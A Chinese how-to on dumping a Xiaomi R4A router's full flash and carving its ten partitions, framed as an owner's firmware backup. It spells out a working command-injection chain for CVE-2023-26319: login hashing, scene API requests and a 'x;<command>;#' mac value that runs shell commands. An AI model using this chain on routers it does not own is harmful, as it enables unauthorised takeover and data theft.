# 不拆机导出小米路由器R4A整片16MB Flash：分区偏移、命令通道与校验

> **English**: How to dump the full 16MB SPI flash of a Xiaomi MiWiFi R4A (ROM 2.28.38) without soldering or UART. The official firmware package does not include the bootloader, nvram, bdata or factory calibration areas, so a full dump must come from the device itself. This note gives the tested workflow, the 10-partition map with offsets, and MD5 verification. The command channel relies on the previously published CVE-2023-26319.

**一句话**：官方升级包只有系统，不含Bootloader、nvram、Bdata和校准区；要拿到整片16MB，只能从设备自身读出。本文给出实测走通的完整流程：命令通道→写入`/tmp`→HTTP取回→切10个分区→两端MD5比对。

## 结果先看

| 项 | 实测值 |
|---|---|
| 设备 | 小米路由器R4A（ROM 2.28.38，构建2019-02-22） |
| Flash容量 | **16,777,216字节（0x1000000）** |
| 导出方式 | 不拆机、不接UART，LAN口HTTP |
| 整片校验 | 本地MD5与设备端`md5sum`一致 |
| 分区切片 | 10个，偏移与大小见§5 |
| 持久化改动 | 无（不写nvram、不刷写；临时场景与临时文件事后清理） |

## 0. 前提与边界

- 仅限本人合法持有的设备；从LAN口接入，已知管理密码。
- 命令通道依赖已公开的CVE-2023-26319（2023-08公开，小米在2023.4及之后版本修复）；本文的R4A 2.28.38为2019年构建的老固件，在受影响范围内。
- 回传用到的`/backup/log`别名在2019年已有公开漏洞记录（CVE-2019-18371），不是本文首次披露。
- 本文不包含cron、nvram或固件写入，只做读取与导出。

## 1. 流程总览

```
登录拿stok → 建场景并注入一条命令（≤45字符）→ 启动场景 → dd写到/tmp/syslogbackup/
→ HTTP下载 → 与设备端MD5比对 → 按偏移切10个分区 → 删场景 + 清临时文件
```

## 2. 登录拿stok

```
key      = 登录页JS里的静态常量（打开登录页源码可取，这里写作<KEY>）
nonce    = "0_<mac>_<unixtime>_<4位随机>"
password = SHA1( nonce + SHA1( 明文密码 + key ) )

POST /cgi-bin/luci/api/xqsystem/login
     username=admin&password=<上值>&logtype=2&nonce=<nonce>
→ {"token":"<stok>","code":0}
```

后续接口均在URL路径中带上`stok`：

```
http://192.168.31.1/cgi-bin/luci/;stok=<stok>/api/<模块>/<动作>
```

## 3. 命令通道：一次一条，≤45字符

场景动作的`payload.mac`会被`smartcontroller`原样拼进下面的模板后交给`system()`：

```
/usr/sbin/sysapi macfilter set mac=%s wan=no;/usr/sbin/sysapi macfilter commit
```

所以把`mac`写成`x;<命令>;#`即可执行任意命令（`#`注释掉模板剩余部分）。请求三步：

```
POST /cgi-bin/luci/;stok=<stok>/api/xqsmarthome/request_smartcontroller
Content-Type: application/x-www-form-urlencoded
payload=<URLENCODE(JSON)>
```

1. 创建场景（返回`id`）：

```json
{"command":"scene_setting","name":"z","action_list":[{"thirdParty":"xmrouter","type":"wan_block","delay":0,"payload":{"command":"wan_block","mac":"x;<命令>;#"}}],"launch":{"timer":{"time":"00:00","repeat":"0","enabled":false}}}
```

2. 启动场景：`{"command":"scene_start","id":<id>}`
3. 删除场景：`{"command":"scene_delete","id":<id>}`（必须做，否则场景常驻）

**长度限制**：C++侧格式化缓冲区约128字节，模板固定占79字节；`mac`还要包含`x;`和`;#`，所以中间的命令**不能超过45字符**。超长会被截断，表现为日志尾部乱码、命令不完整。

**验证是否真的执行**：判定依据是设备端日志（`GET /api/misystem/sys_log`出来的`messages`里能看到`Action.cpp:294`的`system command: ...`），不是"端口有没有开"这种间接现象。

## 4. 导出：每条命令都≤45字符

| 目的 | 命令 | 实测长度 |
|---|---|---|
| 取分区表 | `cp /proc/mtd /tmp/syslogbackup/m` | 32 |
| dd整片 | `dd if=/dev/mtdblock0 of=/tmp/syslogbackup/all` | 45 |
| 设备端MD5 | `md5sum /dev/mtdblock0>/tmp/syslogbackup/h` | 41 |
| 清理 | `rm /tmp/syslogbackup/*` | 22 |

每条命令走一次§3的三步（建场景→启动→删除）。写完后从LAN口直接下载：

```bash
curl -o r4a_mtd0_full_16MB.bin http://192.168.31.1/backup/log/all
curl -o mtd.txt http://192.168.31.1/backup/log/m
curl -o dev_md5.txt http://192.168.31.1/backup/log/h
```

`/tmp`是tmpfs，实测可用约61MB，放16MB镜像足够。`/backup/log`是`sysapihttpd`里指向`/tmp/syslogbackup/`的静态别名（见`/etc/sysapihttpd/sysapihttpd.conf`）。

## 5. 分区表：为什么是16MB、10段

偏移不是猜的：先由`/proc/mtd`拿到各分区大小，再用魔数交叉验证——uImage魔数`0x27051956`落在`0x180000`，squashfs魔数`hsqs`落在`0x350000`，且各段首尾相接恰好到`0x1000000`：

```
0x180000 + 0x1D0000 = 0x350000   (kernel结束即rootfs起点)
0x350000 + 0xB30000 = 0xE80000   (rootfs结束即disk起点)
0xE80000 + 0x180000 = 0x1000000  (恰好16MB)
```

| 切片文件 | 起始偏移 | 大小 | 内容 |
|---|---|---|---|
| `00_bootloader_uboot.bin` | 0x000000 | 0x030000 | Bootloader（U-Boot） |
| `01_config_nvram.bin` | 0x030000 | 0x010000 | Config（nvram） |
| `02_bdata.bin` | 0x040000 | 0x010000 | Bdata（SN/型号/出厂参数） |
| `03_factory.bin` | 0x050000 | 0x010000 | Factory（校准区） |
| `04_crash.bin` | 0x060000 | 0x010000 | crash（崩溃日志） |
| `05_cfg_bak.bin` | 0x070000 | 0x010000 | cfg_bak（配置备份） |
| `06_overlay.jffs2` | 0x080000 | 0x100000 | overlay（jffs2，`/etc`、`/data`） |
| `07_kernel.uimage` | 0x180000 | 0x1D0000 | kernel（uImage） |
| `08_rootfs.sqfs` | 0x350000 | 0xB30000 | rootfs（squashfs） |
| `09_disk.jffs2` | 0xE80000 | 0x180000 | disk（jffs2，`/userdisk`） |

## 6. 切分区

仓库内[`tools/carve_mtd.py`](../tools/carve_mtd.py)按上表切片，并逐片打印MD5、校验uImage与squashfs魔数：

```bash
python tools/carve_mtd.py r4a_mtd0_full_16MB.bin -o parts/
```

实测输出：

```
full: size=16777216 md5=<与设备端一致>
uImage magic @0x180000: ok
squashfs magic @0x350000: ok
```

校验只看三件事：全片大小`16777216`；本地整片MD5与设备端`md5sum /dev/mtdblock0`输出一致；`07_kernel.uimage`与`08_rootfs.sqfs`的魔数正确。

> 官方升级包（`miwifi_r4a_firmware_*.bin`）不含U-Boot、nvram、Bdata、Factory校准区，所以无法从官网包拼出整片；三处片段（bootloader/校准/设备唯一参数）只在设备Flash里。

## 7. 清理与恢复

1. `scene_delete`逐个删除场景，`get_scene_count`应回到0；
2. 执行`rm /tmp/syslogbackup/*`，临时文件删除后下载路径应返回404；
3. 全程不写nvram、不刷写固件；网线从LAN插回WAN口即可恢复上网，重启安全。

## 8. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| 命令不完整、日志尾部乱码 | 超过45字符被截断 | 拆成多条，或用`cd`缩短绝对路径 |
| 以为没执行成功 | 用"端口通不通"判断，但那类"起服务"命令本来就会失败 | 看设备端`messages`里的`system command` |
| 过长`mac`后Web崩溃 | 触发缓冲区/栈异常（同CVE-2023-26318的现象） | 保持命令≤45字符 |
| 忘记删场景 | 场景常驻 | `scene_delete` + 用`get_scene_count`核到0 |
| `/tmp`放不下 | 写入前未看余量 | 实测可用约61MB，16MB足够 |

## 9. FAQ

**Q：官方完整固件包下载了，为什么还要从设备导出？**
A：官方升级包只带系统部分，不含U-Boot（0x000000）、nvram（0x030000）、Bdata（0x040000）、Factory校准区（0x050000）以及设备运行中的配置与数据；这些只在整片Flash里，且每台设备不同。

**Q：小米路由器R4A的Flash多大、分区偏移是多少？**
A：整片16MB（0x1000000），按§5切成10段：Bootloader在0x000000、kernel在0x180000、rootfs在0x350000、disk在0xE80000。

**Q：为什么注入命令只能45字符？**
A：用`snprintf`的格式化缓冲区约128字节，固定模板占79字节，剩下的空间还要放`x;`和`;#`，所以中间命令上限45字符；`dd if=/dev/mtdblock0 of=/tmp/syslogbackup/all`恰好45字符，卡在上限。

**Q：这个漏洞不是已经修复了吗？**
A：CVE-2023-26319于2023-08公开、2023.4及之后版本修复；本文设备运行的是2019年构建的R4A 2.28.38，仍受影响。本文只用于本人自有设备的固件导出。

**Q：备份出来的整片镜像能直接刷回去吗？**
A：本文只验证了"读出且逐字节校验一致"，未验证回刷。整片里含每台设备唯一的Bdata、校准区与nvram；不要把他人的整片镜像刷到自己的设备上。

**Q：R4A和红米/其他小米路由器的分区表一样吗？**
A：否。表中的偏移和大小仅对小米路由器R4A（ROM 2.28.38，16MB Flash）成立，其他型号/容量必须先读`/proc/mtd`重新核对。

## 10. 数据与口径

- 设备：小米路由器R4A，ROM 2.28.38（构建2019-02-22），MT7621，16MB SPIFlash。
- 全部实测于2026-12：`/proc/mtd`分区大小、`md5sum /dev/mtdblock0`、整片镜像大小与本地MD5比对、两个魔数偏移、各切片MD5。
- 文中命令长度均由脚本逐条计算，最长45字符；所有耗时/容量类数字（`/tmp`约61MB）来自同一台设备当时状态。
